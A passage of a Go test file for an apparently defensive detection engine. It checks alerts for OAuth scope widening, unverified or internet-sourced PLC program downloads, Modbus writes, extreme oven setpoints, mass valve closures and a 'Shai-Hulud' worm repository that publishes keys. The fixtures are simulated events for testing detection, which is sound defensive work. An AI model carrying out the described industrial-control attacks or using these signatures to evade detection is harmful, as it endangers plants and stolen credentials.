			agent("token_exchange_response", fields{"scopes": "openid https://www.googleapis.com/auth/userinfo.email https://www.googleapis.com/auth/userinfo.profile Mail.Read"})),
		story("more rights than asked for", "HIGH token_scope_wider",
			agent("token_exchange_request", fields{"scopes": "email Mail.Read"}),
			agent("token_exchange_response", fields{"scopes": "email Mail.Read Mail.Send"})),
	})
}

func TestThirdRoundPlant(t *testing.T) {
	const engineer, plc = "172.20.0.20", "172.20.1.14"
	load := func(from, person string, checked bool, device string) core.SecurityEvent {
		e := said("plc_command", from, fields{"protocol": "s7comm-plus", "command": "DOWNLOAD_BLOCK FB120", "device_id": "PACK4", "device_type": device, "src_zone": "control", "dst_zone": "control", "operator": person, "identity_verified": checked})
		e.DestIP = plc
		return e
	}
	modbus := func(from string, code int) core.SecurityEvent {
		return said("protocol_message", from, fields{"protocol": "modbus", "function_code": code, "src_zone": "control", "dst_zone": "control"})
	}
	set := func(day, value int) core.SecurityEvent {
		return said("scada_command", engineer, fields{"command": "write setpoint", "target": "oven", "value": value, "operator": "m.ito", "day": day})
	}
	valve := func(i int) core.SecurityEvent {
		return said("ot_command", engineer, fields{"command": "close", "target": fmt.Sprint("valve ", i%12), "value": "OFF", "device_id": "batch"})
	}
	repo := func(name, action string) core.SecurityEvent {
		return said("audit_log", "86.49.212.17", fields{"action": action, "user": "mkovac", "resource": "mkovac/" + name, "provider": "github"})
	}
	tell(t, []pair{
		story("engineer loads a program inside the plant", "", load(engineer, "eng.hofstede", true, "plc")),
		story("nobody loads a program", "CRITICAL ot_command_blocked", load(engineer, "unknown", false, "plc")),
		story("engineer loads a program into a safety controller", "CRITICAL ot_command_blocked", load(engineer, "eng.hofstede", true, "safety_controller")),
		story("engineer loads a program from the internet", "CRITICAL", load("203.0.114.9", "eng.hofstede", true, "plc")),
		many("sensor asks for names", "", 90, 4*time.Second, func(int) core.SecurityEvent { return modbus(engineer, 43) }),
		story("first write of a sender", "HIGH modbus_write_command", modbus(engineer, 5)),
		many("values read ten times a second", "", 3000, 100*time.Millisecond, func(int) core.SecurityEvent { return modbus(engineer, 3) }),
		many("oven at its usual heat", "", 60, time.Hour, func(i int) core.SecurityEvent { return set(i, 80+i%3) }),
		story("known worm publishes keys", "CRITICAL package_worm", repo("Shai-Hulud", "repo.create")),
		story("team builds a finder for the worm", "", repo("shai-hulud-detector", "repo.create")),
	})
	loud := func(name string, a attack, want string) {
		if ok, alerts := notice(t, a); !ok || !strings.Contains(alerts, want) {
			t.Errorf("%s: want %s, got %s", name, want, alerts)
		}
	}
	loud("oven far too hot", many("", "", 30, time.Hour, func(i int) core.SecurityEvent { return set(i, map[bool]int{true: 900, false: 80}[i == 29]) }).attack, "HIGH ot_out_of_range")
	loud("twelve valves at once", many("", "", 12, time.Second, valve).attack, "ot_command_burst")
}
